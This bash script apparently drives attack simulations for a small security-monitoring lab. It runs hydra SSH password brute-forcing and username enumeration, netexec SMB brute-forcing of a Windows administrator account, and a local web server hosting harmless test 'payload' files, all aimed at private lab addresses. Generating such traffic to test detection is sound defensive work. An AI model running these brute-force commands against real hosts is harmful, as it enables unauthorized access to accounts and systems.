#!/usr/bin/env bash
set -euo pipefail

WIN_IP="${WIN_IP:-192.168.56.20}"
LNX_IP="${LNX_IP:-192.168.56.30}"
WORDLIST="${WORDLIST:-/usr/share/wordlists/metasploit/unix_passwords.txt}"
WORKDIR="$(mktemp -d)"

ssh_bruteforce() {
  head -n 30 "$WORDLIST" > "$WORKDIR/pw.txt"
  hydra -l root -P "$WORKDIR/pw.txt" -t 4 -s 2200 -f "ssh://$LNX_IP" || true
}

ssh_user_enum() {
  printf '%s\n' admin oracle postgres test deploy ubuntu guest backup > "$WORKDIR/users.txt"
  printf '%s\n' 123456 password admin > "$WORKDIR/pw.txt"
  hydra -L "$WORKDIR/users.txt" -P "$WORKDIR/pw.txt" -t 4 -s 2200 "ssh://$LNX_IP" || true
}

windows_bruteforce() {
  head -n 30 "$WORDLIST" > "$WORKDIR/pw.txt"
  netexec smb "$WIN_IP" -u administrator -p "$WORKDIR/pw.txt" --continue-on-success || true
}

honeypot_bruteforce() {
  printf '%s\n' root admin ubuntu > "$WORKDIR/users.txt"
  printf '%s\n' root toor admin 123 > "$WORKDIR/pw.txt"
  hydra -L "$WORKDIR/users.txt" -P "$WORKDIR/pw.txt" -t 4 "ssh://$LNX_IP" || true
}

payload_server() {
  mkdir -p "$WORKDIR/www"
  printf "Write-Output 'mini-soc-lab-test'\n" > "$WORKDIR/www/hello.ps1"
  printf "echo mini-soc-lab-test\n" > "$WORKDIR/www/test.sh"
  echo "Serving test payloads on port 8000. Press Ctrl+C to stop."
  cd "$WORKDIR/www" && python3 -m http.server 8000
}

case "${1:-}" in
  ssh-bruteforce) ssh_bruteforce ;;
  ssh-user-enum) ssh_user_enum ;;
  windows-bruteforce) windows_bruteforce ;;
  honeypot-bruteforce) honeypot_bruteforce ;;
  payload-server) payload_server ;;
  *)
    echo "Usage: $0 {ssh-bruteforce|ssh-user-enum|windows-bruteforce|honeypot-bruteforce|payload-server}"
    exit 1
    ;;
esac
